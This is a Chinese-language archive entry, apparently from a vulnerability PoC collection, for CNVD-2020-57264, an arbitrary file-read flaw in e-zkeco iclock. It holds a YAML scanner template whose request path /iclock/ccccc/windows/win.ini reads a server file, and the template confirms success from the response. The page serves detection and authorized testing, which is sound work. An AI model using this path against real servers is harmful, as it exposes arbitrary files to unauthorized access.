---
title: 'CNVD-2020-57264: e-zkeco-iclock-fileread'
cve: ''
severity: 高危
type: ''
vendor: ''
product: e-zkeco iclock
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-57264.yaml
biupoc_url: https://poc.biu.life/ti/zLf2-uYo2I9B47SzdeI-ahUMPzPT1VvFPoH9KcIFShBrXcLihV9dgMoARqCTXE1EKYQEr2iduFO2OasmNHH7gA
references:
- https://github.com/chaitin/xray/blob/master/pocs/e-zkeco-cnvd-2020-57264-read-file.yml
- https://avd.aliyun.com/detail?id=AVD-2021-699174
- https://www.ddpoc.com/DVB-2021-2977.html
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+34
---

# CNVD-2020-57264: e-zkeco-iclock-fileread

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zLf2-uYo2I9B47SzdeI-ahUMPzPT1VvFPoH9KcIFShBrXcLihV9dgMoARqCTXE1EKYQEr2iduFO2OasmNHH7gA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：e-zkeco iclock
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

e-zkeco存在本地文件读取漏洞，攻击者可以通过构造恶意请求获取服务器上的任意文件。

## PoC

```yaml
id: CNVD-2020-57264

info:
  name: e-zkeco-iclock-fileread
  author: ThestaRY
  severity: high
  verified: true
  description: |
    e-zkeco存在本地文件读取漏洞，攻击者可以通过构造恶意请求获取服务器上的任意文件。
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2020-57264
  tags: cnvd,cnvd2020,fileread
  created: 2020/12/15

rules:
  r0:
    request:
      method: GET
      path: /iclock/ccccc/windows/win.ini
    expression: |
      response.status == 200 &&
      response.body.ibcontains(b"[fonts]") &&
      response.body.ibcontains(b"[extensions]")
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2020-57264-e-zkeco-iclock-fileread.yaml`](../../pocs/2025/2025_cnvd-2020-57264-e-zkeco-iclock-fileread.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-57264.yaml
- https://github.com/chaitin/xray/blob/master/pocs/e-zkeco-cnvd-2020-57264-read-file.yml
- https://avd.aliyun.com/detail?id=AVD-2021-699174
- https://www.ddpoc.com/DVB-2021-2977.html
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+34
